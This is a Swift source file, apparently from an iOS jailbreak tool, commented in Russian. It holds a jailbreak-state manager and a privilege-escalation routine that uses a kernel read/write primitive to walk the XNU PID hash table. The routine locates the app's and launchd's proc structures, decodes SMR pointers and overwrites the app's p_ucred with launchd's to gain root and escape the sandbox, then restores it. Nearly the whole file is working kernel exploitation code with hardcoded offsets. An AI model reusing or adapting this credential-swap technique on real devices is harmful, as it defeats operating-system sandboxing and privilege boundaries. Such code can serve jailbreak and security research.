import Foundation
import Darwin

// MARK: - System Manager

/// Управляет реестром компонентов и проверяет реальное состояние ядра.
/// Флаг jailbreakActive здесь не подделывается: ответ берётся из krw_is_ready().
final class SystemManager {
    enum ComponentState {
        case running
        case stopped
        case failed
    }

    private let lock = NSLock()
    private var components: [String: ComponentState] = [:]

    /// Регистрация бэкенда не обязательна: проверка идёт напрямую через krw_is_ready().
    func activateJailbreak(completion: @escaping (Bool) -> Void) {
        // Активация примитива ядра выполняется только через TerminusBackend.verifyKernelAccess.
        // Здесь сообщаем фактическое состояние движка, не выставляя ложный true.
        completion(isJailbreakActive())
    }

    func deactivateJailbreak(completion: @escaping (Bool) -> Void) {
        completion(!isJailbreakActive())
    }

    func isJailbreakActive() -> Bool {
        return RPJKrwIsReady()
    }

    func registerComponent(_ name: String, state: ComponentState) {
        lock.lock()
        components[name] = state
        lock.unlock()
    }

    func getComponentState(_ name: String) -> ComponentState? {
        lock.lock()
        defer { lock.unlock() }
        return components[name]
    }
}

// MARK: - Kernel credential switch (root + выход из sandbox приложения)

/// Временное повышение прав процесса через kernel R/W Terminus.
/// Меняется ровно одно 8-байтовое поле ядра: proc_ro->p_ucred текущего
/// процесса заменяется указателем на ucred процесса-донора (launchd, uid 0),
/// после операции исходное значение возвращается на место.
///
/// Смещения взяты из открытых заголовков XNU (bsd/sys/proc_internal.h,
/// bsd/sys/proc_ro.h, bsd/sys/ucred.h) и совпадают с проверенными на железе
/// константами RemoteCall-демо Terminus (demo_target.m: proc_ro = 0x18,
/// proc_ro->task = 0x8, pid = 0x60, pid_hash_link = 0xa0).
/// Перед записью раскладка проверяется чтением: uid текущего процесса из его
/// ucred должен совпасть с getuid(), а uid донора — быть 0. Если проверка не
/// прошла, память ядра не изменяется.
enum KernelPrivilegeEscalation {
    private static let procROOffset: UInt64 = 0x18
    private static let procROUcredOffset: UInt64 = 0x28
    private static let procPIDOffset: UInt64 = 0x60
    private static let procPIDHashLinkOffset: UInt64 = 0xA0
    private static let ucredUIDOffset: UInt64 = 0x18

    struct Session {
        let procRO: UInt64
        let originalUcredRaw: UInt64
        let donorPID: pid_t
        let donorName: String
        let donorUID: UInt32
    }

    /// Захватывает права донора. При успехе процесс уже работает с ucred
    /// донора — обязательно вызвать release(_:) после операции.
    static func acquire(donorPID: pid_t = 1,
                        donorName: String = "launchd") -> (Session?, String?) {
        guard RPJKrwIsReady() else {
            return (nil, "сессия Terminus не активна")
        }
        let base = RPJKrwKernelBase()
        guard base != 0 else {
            return (nil, "неизвестен адрес ядра")
        }
        // 39-битное ядро: base >> 40 == 0xffffff, иначе 42-битное (как в Terminus demo).
        let bits: UInt32 = (base >> 40) == 0xffffff ? 39 : 42

        let descriptorAddress = RecPlayKernelPIDHashDescriptor()
        guard descriptorAddress != 0 else {
            return (nil, "Terminus не выдал адрес PID-hash descriptor")
        }
        var descriptor: UInt64 = 0
        guard read64(descriptorAddress, &descriptor) else {
            return (nil, "не удалось прочитать PID-hash descriptor")
        }
        let shift = UInt32((descriptor >> 48) & 0x3f)
        guard (32...63).contains(shift) else {
            return (nil, "некорректный сдвиг PID-hash descriptor")
        }
        let mask = UInt64.max >> shift
        guard mask >= 7, mask <= UInt64(UInt32.max), (mask & (mask + 1)) == 0 else {
            return (nil, "некорректная маска PID-hash descriptor")
        }
        let table = pointerForAccess(descriptor, bits: bits)
        guard isKernelPointer(table, bits: bits) else {
            return (nil, "некорректный адрес PID-hash таблицы")
        }

        let ownPID = getpid()
        guard let ownProc = resolveProc(pid: ownPID, table: table, mask: mask, bits: bits) else {
            return (nil, "не найден proc текущего процесса (pid \(ownPID))")
        }
        guard let donorProc = resolveProc(pid: donorPID, table: table, mask: mask, bits: bits) else {
            return (nil, "не найден proc донора \(donorName) (pid \(donorPID))")
        }
        guard let ownProcRO = readKernelPointer(ownProc + procROOffset, bits: bits),
              let donorProcRO = readKernelPointer(donorProc + procROOffset, bits: bits) else {
            return (nil, "не прочитан proc_ro")
        }
        var ownUcredRaw: UInt64 = 0
        var donorUcredRaw: UInt64 = 0
        guard read64(ownProcRO + procROUcredOffset, &ownUcredRaw),
              read64(donorProcRO + procROUcredOffset, &donorUcredRaw) else {
            return (nil, "не прочитан p_ucred")
        }
        let ownUcred = decodeSMRPointer(ownUcredRaw, bits: bits)
        let donorUcred = decodeSMRPointer(donorUcredRaw, bits: bits)
        guard isKernelPointer(ownUcred, bits: bits),
              isKernelPointer(donorUcred, bits: bits) else {
            return (nil, "p_ucred не является указателем ядра")
        }
        var ownUID: UInt32 = 0
        var donorUID: UInt32 = 0
        guard read32(ownUcred + ucredUIDOffset, &ownUID),
              read32(donorUcred + ucredUIDOffset, &donorUID) else {
            return (nil, "не удалось прочитать uid из ucred")
        }
        guard ownUID == UInt32(getuid()) else {
            return (nil, "раскладка ucred не подтверждена: uid \(ownUID) != \(getuid())")
        }
        guard donorUID == 0 else {
            return (nil, "донор \(donorName) не root (uid \(donorUID))")
        }

        var newValue = donorUcredRaw
        guard RPJKrwKwrite(ownProcRO + procROUcredOffset, &newValue,
                           MemoryLayout<UInt64>.size) == RPJKrwStatusOKValue() else {
            return (nil, "kwritebuf(p_ucred) не выполнен: \(RPJKrwLastError())")
        }
        return (Session(procRO: ownProcRO,
                        originalUcredRaw: ownUcredRaw,
                        donorPID: donorPID,
                        donorName: donorName,
                        donorUID: donorUID), nil)
    }

    /// Возвращает процессу исходный ucred.
    @discardableResult
    static func release(_ session: Session) -> Bool {
        var original = session.originalUcredRaw
        let status = RPJKrwKwrite(session.procRO + procROUcredOffset, &original,
                                  MemoryLayout<UInt64>.size)
        return status == RPJKrwStatusOKValue()
    }

    // MARK: Kernel memory helpers

    private static func read64(_ address: UInt64, _ value: inout UInt64) -> Bool {
        return RPJKrwKread(address, &value, MemoryLayout<UInt64>.size) == RPJKrwStatusOKValue()
    }

    private static func read32(_ address: UInt64, _ value: inout UInt32) -> Bool {
        return RPJKrwKread(address, &value, MemoryLayout<UInt32>.size) == RPJKrwStatusOKValue()
    }

    private static func readKernelPointer(_ address: UInt64, bits: UInt32) -> UInt64? {
        var raw: UInt64 = 0
        guard read64(address, &raw) else { return nil }
        let resolved = pointerForAccess(raw, bits: bits)
        return isKernelPointer(resolved, bits: bits) ? resolved : nil
    }

    private static func resolveProc(pid: pid_t, table: UInt64, mask: UInt64,
                                    bits: UInt32) -> UInt64? {
        let index = UInt64(pidHash(UInt32(truncatingIfNeeded: pid))) &
            (mask & UInt64(UInt32.max))
        var rawLink: UInt64 = 0
        guard read64(table + index * UInt64(MemoryLayout<UInt64>.size), &rawLink) else {
            return nil
        }
        for _ in 0..<24 {
            guard rawLink != 0 else { return nil }
            let link = pointerForAccess(rawLink, bits: bits)
            guard isKernelPointer(link, bits: bits), link >= procPIDHashLinkOffset else {
                return nil
            }
            let candidate = link - procPIDHashLinkOffset
            var candidatePID: UInt32 = 0
            guard read32(candidate + procPIDOffset, &candidatePID) else { return nil }
            if candidatePID == UInt32(truncatingIfNeeded: pid) {
                return candidate
            }
            guard read64(link, &rawLink) else { return nil }
        }
        return nil
    }

    /// Хеш pid из XNU (phash): те же константы, что в demo_target.m Terminus.
    private static func pidHash(_ pid: UInt32) -> UInt32 {
        var value = pid
        value ^= value >> 16
        value = value &* 0x7feb352d
        value ^= value >> 15
        value = value &* 0x846ca68b
        value ^= value >> 16
        return value
    }

    private static func canonicalize(_ raw: UInt64, bits: UInt32) -> UInt64 {
        guard bits == 39 || bits == 42 else { return 0 }
        let mask = (UInt64(1) << bits) - 1
        var value = raw & mask
        if value & (UInt64(1) << (bits - 1)) != 0 {
            value |= ~mask
        }
        return value
    }

    private static func pointerForAccess(_ raw: UInt64, bits: UInt32) -> UInt64 {
        let canonical = canonicalize(raw, bits: bits)
        let tagMask: UInt64 = 0x0f00000000000000
        return bits == 42
            ? (canonical & ~tagMask) | (raw & tagMask)
            : canonical
    }

    private static func isKernelPointer(_ value: UInt64, bits: UInt32) -> Bool {
        let canonical = canonicalize(value, bits: bits)
        let top = canonical >> 32
        if bits == 39 {
            return canonical != 0 && top >= 0xffffffc0 && top <= 0xfffffff0
        }
        return canonical != 0 && top >= 0xfffffc00 && top <= 0xfffffeff
    }

    /// Декодирует SMR-указатель (proc_ro->p_ucred хранится как SMR_POINTER).
    /// Портировано из demo_target.m Terminus без изменений семантики.
    private static func decodeSMRPointer(_ raw: UInt64, bits: UInt32) -> UInt64 {
        if bits == 39 {
            var value = canonicalize(raw, bits: bits)
            let smrBit: UInt64 = UInt64(2) << 37
            let compact: UInt64 = 0xffffffffffffc000 & ~smrBit
            let pointer: UInt64 = 0xffffffffffffffe0 & ~smrBit
            if (value & smrBit) == 0 {
                if value != 0 { value = (value & compact) | smrBit }
            } else {
                value = (value & pointer) | smrBit
            }
            return canonicalize(value, bits: bits)
        }
        let mask: UInt64 = (UInt64(1) << 42) - 1
        let sign: UInt64 = UInt64(1) << 41
        var value = raw & mask
        if (value & sign) == 0 {
            if value == 0 { return 0 }
            value = (value & ~UInt64(0x3fff) & ~sign) | sign
        } else {
            value &= ~UInt64(0x1f)
        }
        let canonical = canonicalize(value, bits: bits)
        let tagMask: UInt64 = 0x0f00000000000000
        return (canonical & ~tagMask) | (raw & tagMask)
    }
}
